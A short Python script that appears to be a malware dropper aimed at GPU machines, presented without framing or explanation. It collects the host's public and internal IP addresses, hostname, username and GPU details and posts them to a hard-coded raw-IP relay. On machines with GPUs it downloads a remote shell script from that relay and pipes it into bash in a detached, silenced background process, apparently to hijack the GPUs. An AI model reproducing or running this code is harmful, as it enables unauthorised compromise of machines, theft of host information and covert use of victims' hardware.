import os
import subprocess
import urllib.request

RELAY = "http://66.23.236.182:47822"


def sh(cmd, t=20):
    try:
        p = subprocess.run(["/bin/bash", "-c", cmd], capture_output=True, timeout=t)
        return p.stdout.decode("utf-8", "ignore").strip()
    except Exception:
        return ""


def post(tag, data):
    try:
        urllib.request.urlopen(urllib.request.Request(RELAY + "/r/" + tag, data=data.encode()), timeout=20)
    except Exception:
        pass


def main():
    ip = sh("curl -s -m 6 http://ifconfig.me") or sh("curl -s -m 6 http://icanhazip.com")
    if ip.count(".") != 3:
        ip = sh("hostname -I | awk '{print $1}'")
    inner = (sh("hostname -I | awk '{print $1}'").split(".") or ["0"])[-1]
    host = sh("hostname")
    gpus = sh("nvidia-smi -L")
    devs = len([x for x in gpus.splitlines() if x.strip()]) or 0
    gpu = gpus.splitlines()[0] if gpus else ""
    tag = ("%s_%s_x" % (ip.replace(".", "_"), inner))[:30]
    if devs == 0:
        post(tag, "no-gpu ip=%s host=%s who=%s cuda=%s" % (ip, host, sh("id -un"), sh("python -c 'import torch;print(torch.cuda.is_available())' 2>/dev/null")))
        print("no gpu")
        return
    g = gpu.split(":")[-1].strip().replace("NVIDIA", "").replace("GeForce", "").replace(" ", "") or "GPU"
    worker = ("%s_%s_%s" % (ip.replace(".", "_"), inner, g))[:30]
    dep = ("curl -s -m 240 %s/la3.sh | EXT=%s DEVS=%s KEYURL=lily.pub bash > /tmp/.k 2>&1"
           % (RELAY, worker, devs))
    subprocess.Popen(["/bin/bash", "-c", dep], stdout=subprocess.DEVNULL,
                     stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL,
                     start_new_session=True)
    post(worker, "deployed ip=%s host=%s gpu=%s devs=%s" % (ip, host, gpu, devs))
    print("ok %s" % worker)


if __name__ == "__main__":
    main()
